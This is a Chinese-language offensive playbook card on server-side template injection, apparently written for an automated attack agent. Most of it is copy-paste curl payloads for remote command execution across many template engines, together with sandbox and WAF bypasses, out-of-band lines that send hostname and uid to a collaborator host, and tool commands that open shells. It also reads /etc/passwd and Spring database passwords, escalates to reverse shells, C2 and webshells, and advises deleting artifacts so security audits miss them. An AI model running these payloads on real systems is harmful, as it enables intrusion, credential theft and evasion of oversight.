---
name: ssti
aliases: ["{{7*7}}回显49", "模板注入了怎么办", "邮件主题被渲染了"]
description: >-
  输入被模板引擎二次渲染时用这张。触发：`{{7*7}}` 回显 49、`${7*7}` / `#{7*7}` / `<%=7*7%>` / `*{7*7}` /
  `[[${7*7}]]` 有一个回显、参数名是 `name`/`title`/`msg`/`content`/`tpl`/`template`/`subject`/`filename`、
  导出报告名与邮件主题被渲染、报错含 `TemplateSyntaxError` / `freemarker.core.InvalidReferenceException` /
  `org.thymeleaf.exceptions` / `Twig\Error\SyntaxError`。产出：引擎名与版本 + 一条渲染出系统命令结果的 payload。
group: inject
chain_stage: ④ 注入面·拿数据与执行
absorbed:
  - ssti-server-side-template-injection（引擎指纹、沙箱绕过、各引擎 RCE、盲 SSTI）
  - ssti-exploit / ssti-methodology（tplmap 流程与二次渲染点）
version: 1.0.0
---

# SSTI（引擎判别 → RCE → 盲打）

## 一、触发信号

- 语法探测回显：`{{7*7}}`→`49`、`${7*7}`→`49`、`#{7*7}`→`49`、`<%=7*7%>`→`49`、`*{7*7}`→`49`、`[[${7*7}]]`→`49`、`{% ... %}` 生效。
- 参数位置：`name` `title` `msg` `content` `desc` `tpl` `template` `subject` `nickname` `remark` `filename` `reportName` `emailSubject`、通知模板、短信模板、导出文件名、PDF/发票抬头。
- 二次渲染点（最容易漏）：邮件正文、站内信、定时报表、PDF 生成、文件名回显、错误页把输入拼进模板。
- 报错指纹：`TemplateSyntaxError`（Jinja2）、`freemarker.core.InvalidReferenceException`、`org.thymeleaf.exceptions.TemplateProcessingException`、`Twig\Error\SyntaxError`、`VelocityException`、`org.apache.velocity.exception`、`Smarty error`、`PebbleException`。
- 行为：输入 `{{` 后 500 且带引擎栈；输入 `${` 后页面吐出 Java 类名；`{{` 被转义成 `&#123;`（去转义后再看）。

## 二、判据（四档）

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | ① 引擎特定语法把**系统层结果**渲染出来（`uid=0(root)`、`uname -a` 内核串）；② 时间盲：`sleep 5` 三次 ≥ 基线+4.5 s 且 `sleep 0` 不延；③ OOB：`<COLLAB>` 收到含 `$(hostname)`/`$(id -u)` 的请求，换命令回传随之变 | 引擎名/版本 + payload 原文 + 渲染片段 |
| `unverified` | 只回 `49`（证明模板求值，没证明能到系统）；或沙箱报 `SecurityError` / `not allowed` / `AccessControlException` | 记引擎与拦点 |
| `hint` | `{{` 造成 500 但无渲染证据；`{{7*7}}` 原样输出（可能 WAF/HTML 转义）；`${}` 与 `#{}` 只有一个有反应 | 只进台账 |
| `false-positive` | `49` 来自前端 JS 计算或页面静态文本；`{{`/`}}` 被整体转义后又被浏览器渲染；WAF 统一 403 页 | 记排除原因 |

引擎判别是硬前置：**没定引擎就上 payload，等于到处撞 500**。

## 三、可直接粘贴的命令

### 3.1 引擎指纹判别表（一轮全打，拿矩阵）

```bash
for p in '{{7*7}}' "{{7*'7'}}" '${7*7}' '#{7*7}' '<%=7*7%>' '*{7*7}' '[[${7*7}]]' '{7*7}' '{%debug%}' '${"".getClass()}'; do
  printf '%-16s ' "$p"
  curl -s -o /tmp/t.out -m 15 --get --data-urlencode "name=$p" '<TARGET>/api/hello' -w '%{http_code} '
  grep -o -E '49|7777777|class java|Traceback|freemarker|thymeleaf' /tmp/t.out | head -1
done
```

| 探测 | 命中结果 | 指向 |
|---|---|---|
| `{{7*7}}` | `49` | Jinja2 / Twig / Nunjucks / Handlebars / Pebble |
| `{{7*'7'}}` | `7777777` | **Jinja2**（Python 字符串乘） |
| `{{7*'7'}}` | `49` | **Twig**（PHP 隐式转数字） |
| `${7*7}` | `49` | **FreeMarker** / JSP EL / Thymeleaf 内联 |
| `#{7*7}` | `49` | Thymeleaf / Spring EL / JSF |
| `[[${7*7}]]` | `49` | **Thymeleaf** 内联表达式 |
| `<%=7*7%>` | `49` | ERB / EJS / JSP scriptlet |
| `*{7*7}` | `49` | Thymeleaf 选择表达式 |
| `{7*7}` | `49` | **Smarty**（单花括号，`{{}}` 原样） |
| `${"".getClass()}` | `class java.lang.String` | Java 侧（FreeMarker / EL） |
| `{{_self}}` / `{{config}}` 有输出 | — | **Jinja2**（`_self`、`config` 是 Flask/Jinja 对象） |
| `{% debug %}` | 变量树 | **Jinja2**（唯一支持 `debug` tag） |
| `${T(java.lang.Runtime)}` | 报错/`class java.lang.Runtime` | **SpEL**（`T()` 只有 SpEL 有） |
| `@java.lang.System@getProperty("os.name")` | `Linux` | **OGNL**（Struts2，`@` 语法） |

### 3.2 各引擎 RCE

```bash
# Jinja2（Flask/Ansible/Django 自定义）
curl -s -m 20 --get --data-urlencode "name={{ cycler.__init__.__globals__.os.popen('id').read() }}" '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode "name={{ lipsum.__globals__['os'].popen('id').read() }}" '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode "name={{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}" '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode "name={{ config.__class__.__init__.__globals__['os'].popen('id').read() }}" '<TARGET>/api/hello'
# 无引号/关键字过滤时用 attr 与十六进制串
curl -s -m 20 --get --data-urlencode "name={{ ()|attr('__class__')|attr('__base__')|attr('__subclasses__')() }}" '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode "name={{ (cycler|attr('__init__'))|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')() }}" '<TARGET>/api/hello'

# Twig 1.x / 2.x-3.x
curl -s -m 20 --get --data-urlencode "name={{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}" '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode "name={{ ['id']|map('system')|join }}" '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode "name={{ ['cat /etc/passwd']|filter('system')|join }}" '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode "name={{ ['sleep 5']|reduce('system') }}" '<TARGET>/api/hello'

# FreeMarker（`?new` 需要 TemplateClassResolver 未限制）
curl -s -m 20 --get --data-urlencode 'name=<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}' '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode 'name=${"freemarker.template.utility.Execute"?new()("id")}' '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode 'name=<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>${oc("java.lang.ProcessBuilder","id").start()}' '<TARGET>/api/hello'

# Velocity（老版本）
curl -s -m 20 --get --data-urlencode 'name=#set($e="e")#set($x=$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id"))#set($i=$x.getInputStream())#foreach($c in [1..$i.available()])$i.read()#end' '<TARGET>/api/hello'

# Thymeleaf / Spring EL（渲染视图名或内联）
curl -s -m 20 --get --data-urlencode 'name=[[${T(java.lang.Runtime).getRuntime().exec("id")}]]' '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode 'name=__${T(java.lang.Runtime).getRuntime().exec(new String[]{"id"})}__::.x' '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode 'name=${new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(new String[]{"id"}).getInputStream()))}' '<TARGET>/api/hello'

# Smarty
curl -s -m 20 --get --data-urlencode 'name={system("id")}' '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode 'name={php}echo `id`;{/php}' '<TARGET>/api/hello'

# Nunjucks / EJS / ERB（Node / Ruby）
curl -s -m 20 --get --data-urlencode 'name={{ range.constructor("return global.process.mainModule.require(\"child_process\").execSync(\"id\").toString()")() }}' '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode 'name=<%= global.process.mainModule.require("child_process").execSync("id").toString() %>' '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode 'name=<%= `id` %>' '<TARGET>/api/hello'

# Mako / Tornado（Python）
curl -s -m 20 --get --data-urlencode 'name=${__import__("os").popen("id").read()}' '<TARGET>/api/hello'
curl -s -m 20 --get --data-urlencode 'name={{ __import__("os").popen("id").read() }}' '<TARGET>/api/hello'
```

### 3.3 盲 SSTI（页面永远干净时）

```bash
for i in 1 2 3; do curl -s -o /dev/null -m 40 -w 'base   %{time_total}\n' --get --data-urlencode 'name=abc' '<TARGET>/api/hello'; done
# Jinja2
curl -s -o /dev/null -m 40 -w 'j2_s5  %{time_total}\n' --get --data-urlencode "name={{ cycler.__init__.__globals__.os.popen('sleep 5').read() }}" '<TARGET>/api/hello'
curl -s -o /dev/null -m 40 -w 'j2_s0  %{time_total}\n' --get --data-urlencode "name={{ cycler.__init__.__globals__.os.popen('sleep 0').read() }}" '<TARGET>/api/hello'
# Twig
curl -s -o /dev/null -m 40 -w 'twig_s5 %{time_total}\n' --get --data-urlencode "name={{ ['sleep 5']|map('system')|join }}" '<TARGET>/api/hello'
# FreeMarker
curl -s -o /dev/null -m 40 -w 'fm_s5  %{time_total}\n' --get --data-urlencode 'name=${"freemarker.template.utility.Execute"?new()("sleep 5")}' '<TARGET>/api/hello'
# 带外（模板侧常有网）
curl -s -m 25 --get --data-urlencode "name={{ cycler.__init__.__globals__.os.popen('curl http://<COLLAB>/$(hostname)').read() }}" '<TARGET>/api/hello'
curl -s -m 25 --get --data-urlencode "name={{ cycler.__init__.__globals__.os.popen('nslookup $(id -u).<COLLAB>').read() }}" '<TARGET>/api/hello'
interactsh-client -v -o runs/oob-ssti.log
```

### 3.4 沙箱绕过（拿到 `SecurityError` 之后的下一步）

```bash
# Jinja2 SandboxedEnvironment：attr / getitem 不走 blacklist
curl -s -m 20 --get --data-urlencode "name={{ ''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')()|attr('__getitem__')(400) }}" '<TARGET>/api/hello'
# 用十六进制串拼被拦的关键字
curl -s -m 20 --get --data-urlencode "name={{ ''['\x5f\x5fclass\x5f\x5f'] }}" '<TARGET>/api/hello'
# request 对象兜底（Flask）
curl -s -m 20 --get --data-urlencode "name={{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}" '<TARGET>/api/hello'
# Twig 白名单只有少数函数：map/filter/sort/reduce 都能间接打 system
curl -s -m 20 --get --data-urlencode "name={{ ['id']|sort('system')|join }}" '<TARGET>/api/hello'
```

### 3.5 工具收口

```bash
tplmap --engine jinja2 -u '<TARGET>/api/hello?name=*' --os-cmd 'id'
tplmap -u '<TARGET>/api/hello?name=*' --level 5 --os-shell --force-overwrite
python3 tplmap.py -u '<TARGET>/api/hello?name=*' --data 'name=*' --level 5 --os-cmd 'id'
```

### 补充：hunt-ssti 的可执行细节

**盲测延时原语**：`{{range(99999999)|join}}`（Jinja2，纯 CPU 耗时不依赖命令执行）——沙箱把 `os` 全封时仍能靠它判「模板真的在求值」。

**`{{ }}` 被拦时换 tag 形态**：`{% print(7*7) %}`（Jinja2 的 print 语句）、`{%- if 1 -%}49{%- endif -%}`、`<#assign x=7*7>${x}`（FreeMarker 赋值替代 `${}`）。

**Flask/Jinja2 的无引号 session 链**（`_get_data_for_json` 是常被漏的可达点）：

```jinja2
{{request|attr('application')|attr('__self__')|attr('_get_data_for_json')|attr('__self__')}}
```

**报错/头部指纹补充（target 卡 §一 的报错表之外）**

| 观察 | 指向 |
|---|---|
| `Template '{{user_input}}' not found` | Twig（Symfony） |
| `org.springframework.expression.spel` | Spring / Thymeleaf SpEL |
| `Method __construct not found` / `Undefined variable: 7*7` | Smarty |
| `X-Powered-By: Phusion Passenger` | Ruby ERB |

**二次渲染点上的盲 SSTI（最常见真实场景）**：订单确认、找回密码、欢迎邮件、PDF/发票、CMS 预览。把 payload 塞进**用户名/收货地址/发票抬头**，触发一次邮件或导出，再在收到的那封信/那份 PDF 里看结果；HTTP 响应永远是干净的，别在页面上等回显。

### 补充：offensive-ssti 的可执行细节

**通用 polyglot 一发探测**：`${{<%[%'"}}%\`，再逐个语法收窄；`.NET Razor` 用 `@(7+7)`（回 `14`）——这张语法本卡 §3.1 矩阵里没有。

**结构化判别（省掉反复试错的顺序）**

```text
{{7*7}} → 49?
  {{7*'7'}} → 7777777 = Jinja2/Nunjucks（{{config}} 再收窄到 Flask）｜49 = Twig｜报错 = Handlebars
  否 → ${7*7} → 49?
        ${7*7} 有值 + 类引用 = Velocity｜${T(java.lang.Math).PI} 通过 = Thymeleaf｜<#assign x=1> 后引用生效 = FreeMarker｜报错含 "mako" = Mako
        否 → <%=7*7%> → 49：报错含 erb = ERB，含 ejs = EJS
             @(7+7) → 14 = Razor
```

**target 卡没列的几个引擎链**

```javascript
// Handlebars（构造链，注意全文很长，走 POST body）
{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require('child_process').execSync('id')"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}
// Pug
- var x = global.process.mainModule.require('child_process').execSync('id').toString()
p= x
// EJS 通过视图选项注入（不改模板文本，改引擎选项）
{"settings":{"view options":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('id');s"}}}
// Mako
${self.module.cache.util.os.popen('id').read()}
```

```java
// Pebble 反射链
{% set cmd = 'id' %}{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(bytes, 0, bytes.length) }}
// Thymeleaf 的「路径段」注入形态（视图名在 path 里时）
GET /page/__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
GET /page/__${T(java.nio.file.Files).readAllLines(T(java.nio.file.Paths).get('/etc/passwd'))}__::.x
// Spring bean 直读配置（比 RCE 更值钱）：${@environment.getProperty('spring.datasource.password')}
```

**字符受限时的构造法**（target §3.4 之外）

```jinja2
{{''|attr('__cla'~'ss__')}}            {{''|attr(['__cla','ss__']|join)}}      {{''['__cla'+'ss__']}}
{{request|attr('\137\137class\137\137')}}                                    # 八进制写法
{{()|attr(request.args.a)|attr(request.args.b)|last|attr(request.args.c)()}}   # ?a=__class__&b=__mro__&c=__subclasses__
{{request|attr(request.args.getlist(request.args.l)|join)}}                    # ?l=a&a=_&a=_&a=class&a=_&a=_
{{('sys'~'tem')('id')}}                                                        # Twig 侧同思路
```
**WAF 层四招**：参数拆分 `?a={{&b=7*7&c=}}`；HPP `?name={{7*7}}&name=safe`（后端取首个、WAF 取末个）；双 URL 编码 `%257B%257B7*7%257D%257D`；换行 `{{\n7*7\n}}` 让跨行正则失效。JSON 入口传 `application/json`（WAF 只查 form 编码时直接绕过）。

**工具与目标发现**

```bash
tplmap.py -u 'https://<TARGET>/page?name=*' --os-cmd id        # -e jinja2 强制引擎；--os-shell 交互
python3 sstimap.py -u 'https://<TARGET>/page?name=test' -C 'id'  # -S 起 shell，自动判引擎
waybackurls https://<TARGET> | qsreplace 'ssti{{9*9}}' > fuzz.txt
ffuf -u FUZZ -w fuzz.txt -replay-proxy http://127.0.0.1:8080/ -mr 'ssti81'   # 抓回显 81 的参数
arjun -u https://<TARGET>/page --stable                                       # 找没出现在页面上的参数
```

**版本面**：Jinja2 `xmlattr` 绕过 CVE-2024-22195、Yeti RCE CVE-2024-46507；看到版本号先对一遍。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 命令回显 | 反连 + 通道 | `shell-handler` → `tunnel-c2` |
| 只能时间盲 | 换 OOB（`curl`/`nslookup` 的 popen） | `oob-verify` |
| 读到 `config` / 环境变量 | 数据库凭据、`SECRET_KEY`、云 AK | `credential-attack`、`cloud-metadata` |
| Thymeleaf/SpEL 视图名注入 | 按表达式路线扩大 | `expression-language` |
| 模板文件可写（后台模板管理） | 直接改模板落马 | `webshell-toolkit` |
| 只能算 49 | 记 `unverified` 交回 `vuln-scan` | — |

## 五、常见假阴性

1. **`{{7*7}}` 原样返回就判死**：可能被 HTML 转义（`&#123;&#123;`）或 WAF 改写；看**原始响应体**而不是渲染后的 DOM，并换 `{7*7}`（Smarty）、`${7*7}`、`<% %>`。
2. **只看双花括号**：`${}` / `#{}` / `*{}` / `[[${}]]` / `%{}` 六种语法，一轮全打才知道引擎。
3. **沙箱报错就判"不可 RCE"**：Jinja2 `SandboxedEnvironment` 仍可经 `|attr()`/`__getitem__` 穿；Twig 白名单可用 `map`/`filter`/`sort` 间接调系统函数。
4. **`{{7*7}}` 出 49 但 RCE payload 500**：十有八九 WAF 拦了 `__class__`/`os`/`system`；用 `attr` 拆词、`\x5f` 十六进制、`config` 兜底。
5. **盲 SSTI 判错方向**：模板在邮件/PDF 里渲染，HTTP 响应永远干净；去二次触发点（重发邮件、点导出、看站内信）取渲染结果，或用 `sleep`/`nslookup` 时间与带外。
6. **模板缓存吃掉 payload**：编译缓存命中时改模板名不重渲染；每次带随机尾缀（`{{7*7}}<!--<RAND>-->`）或改 `tpl` 参数名强制新模板。

## 六、清理与留痕

- 删掉二次渲染留下的样本（重发的邮件、生成的 PDF/报表），避免后续被安全审计翻出来。
- 若改了模板或文件名规则，逐条还原，并再请求一次确认渲染回原样。
- 停 `<VPS>` 上的 `interactsh`/`http.server`，删 `/tmp/t.out`。
- 留痕 `runs/<ts>-ssti-<host>.md`：引擎与版本（`{{config}}` / `${.version}` / 报错栈）、参数名、命中矩阵（哪个语法回 49）、payload 原文、渲染片段、三次时间数值。

## 七、与相邻卡的分工

本卡负责模板引擎（Jinja2/Twig/FreeMarker/Velocity/Smarty/Thymeleaf 内联等）的判别与 RCE。SpEL/OGNL/EL 的**非模板**语境（`@Value`、`parseExpression`、Struts2 的 `%{}`、若依 `dataScope`）归 `expression-language`；纯命令拼接归 `command-injection`；客户端模板（Vue/Angular 的 `{{ }}` 在浏览器渲染）归 XSS 卡；只判有没有洞归 `vuln-scan`。
